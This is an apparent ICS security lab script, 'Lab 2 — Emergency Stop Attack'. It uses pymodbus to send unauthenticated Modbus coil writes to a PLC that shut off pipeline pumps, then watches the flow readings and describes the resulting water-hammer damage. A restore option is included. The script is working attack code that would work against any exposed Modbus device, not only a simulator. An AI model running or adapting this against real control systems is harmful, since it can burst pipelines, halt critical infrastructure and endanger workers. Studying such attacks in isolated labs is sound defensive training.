#!/usr/bin/env python3
"""
Lab 2 — Emergency Stop Attack: Oil & Gas Pump Station
Writes False to pump start coils with no authentication.
In a real pipeline this causes water hammer — a destructive pressure surge.

Run: python3 scripts/02_stop_pumps.py
     python3 scripts/02_stop_pumps.py --pump 1
     python3 scripts/02_stop_pumps.py --restore
"""
import os, sys, time, argparse
from pymodbus.client import ModbusTcpClient
from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP   = os.getenv("PLC_IP",   "192.168.2.10")
PLC_PORT = int(os.getenv("PLC_PORT", "502"))

PUMP1_COIL = 0    # %QX0.0
PUMP2_COIL = 8    # %QX1.0


def show_state(client, label):
    c  = client.read_coils(0, count=12, slave=1)
    ir = client.read_input_registers(0, count=6, slave=1)
    if c.isError() or ir.isError():
        return
    running1 = c.bits[0]
    running2 = c.bits[8]
    flow_in  = ir.registers[3]
    flow_out = ir.registers[4]
    col1 = Fore.GREEN if running1 else Fore.RED
    col2 = Fore.GREEN if running2 else Fore.RED
    print(f"  {label:<20} Pump1: {col1}{'RUN' if running1 else 'STOP'}{Style.RESET_ALL}  "
          f"Pump2: {col2}{'RUN' if running2 else 'STOP'}{Style.RESET_ALL}  "
          f"Flow in: {flow_in} m³/h  Flow out: {flow_out} m³/h")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--pump", choices=["1", "2", "both"], default="both")
    parser.add_argument("--restore", action="store_true", help="Restart pumps")
    args = parser.parse_args()

    print(f"\n{Fore.RED}{'='*62}")
    print(f"  Emergency Stop Attack — {PLC_IP}:{PLC_PORT}")
    print(f"{'='*62}{Style.RESET_ALL}\n")

    client = ModbusTcpClient(PLC_IP, port=PLC_PORT)
    if not client.connect():
        print(f"{Fore.RED}[!] Cannot connect{Style.RESET_ALL}")
        sys.exit(1)

    print(f"{Fore.YELLOW}[*] Pre-attack state:{Style.RESET_ALL}")
    show_state(client, "Before")

    if args.restore:
        print(f"\n{Fore.GREEN}[*] Restoring pumps...{Style.RESET_ALL}")
        if args.pump in ("1", "both"):
            client.write_coil(PUMP1_COIL, True, slave=1)
        if args.pump in ("2", "both"):
            client.write_coil(PUMP2_COIL, True, slave=1)
        time.sleep(1)
        show_state(client, "After restore")
    else:
        print(f"\n{Fore.RED}[*] Sending STOP command(s)...{Style.RESET_ALL}")
        if args.pump in ("1", "both"):
            r = client.write_coil(PUMP1_COIL, False, slave=1)
            status = "OK" if not r.isError() else "FAILED"
            print(f"  Coil[0] pump1_start → False  [{status}]")
        if args.pump in ("2", "both"):
            r = client.write_coil(PUMP2_COIL, False, slave=1)
            status = "OK" if not r.isError() else "FAILED"
            print(f"  Coil[8] pump2_start → False  [{status}]")

        print(f"\n{Fore.YELLOW}[*] Monitoring process response (5s):{Style.RESET_ALL}")
        for i in range(5):
            time.sleep(1)
            show_state(client, f"t+{i+1}s")

        print(f"\n{Fore.RED}  Physical impact:{Style.RESET_ALL}")
        print(f"  • Sudden pump stop in a pressurised pipeline causes WATER HAMMER")
        print(f"  • Pressure wave travels at ~1200 m/s — can burst pipes and valves")
        print(f"  • Recovery may require manual restart and pressure bleed-off")
        print(f"\n  Restore: python3 scripts/02_stop_pumps.py --restore\n")

    client.close()


if __name__ == "__main__":
    main()
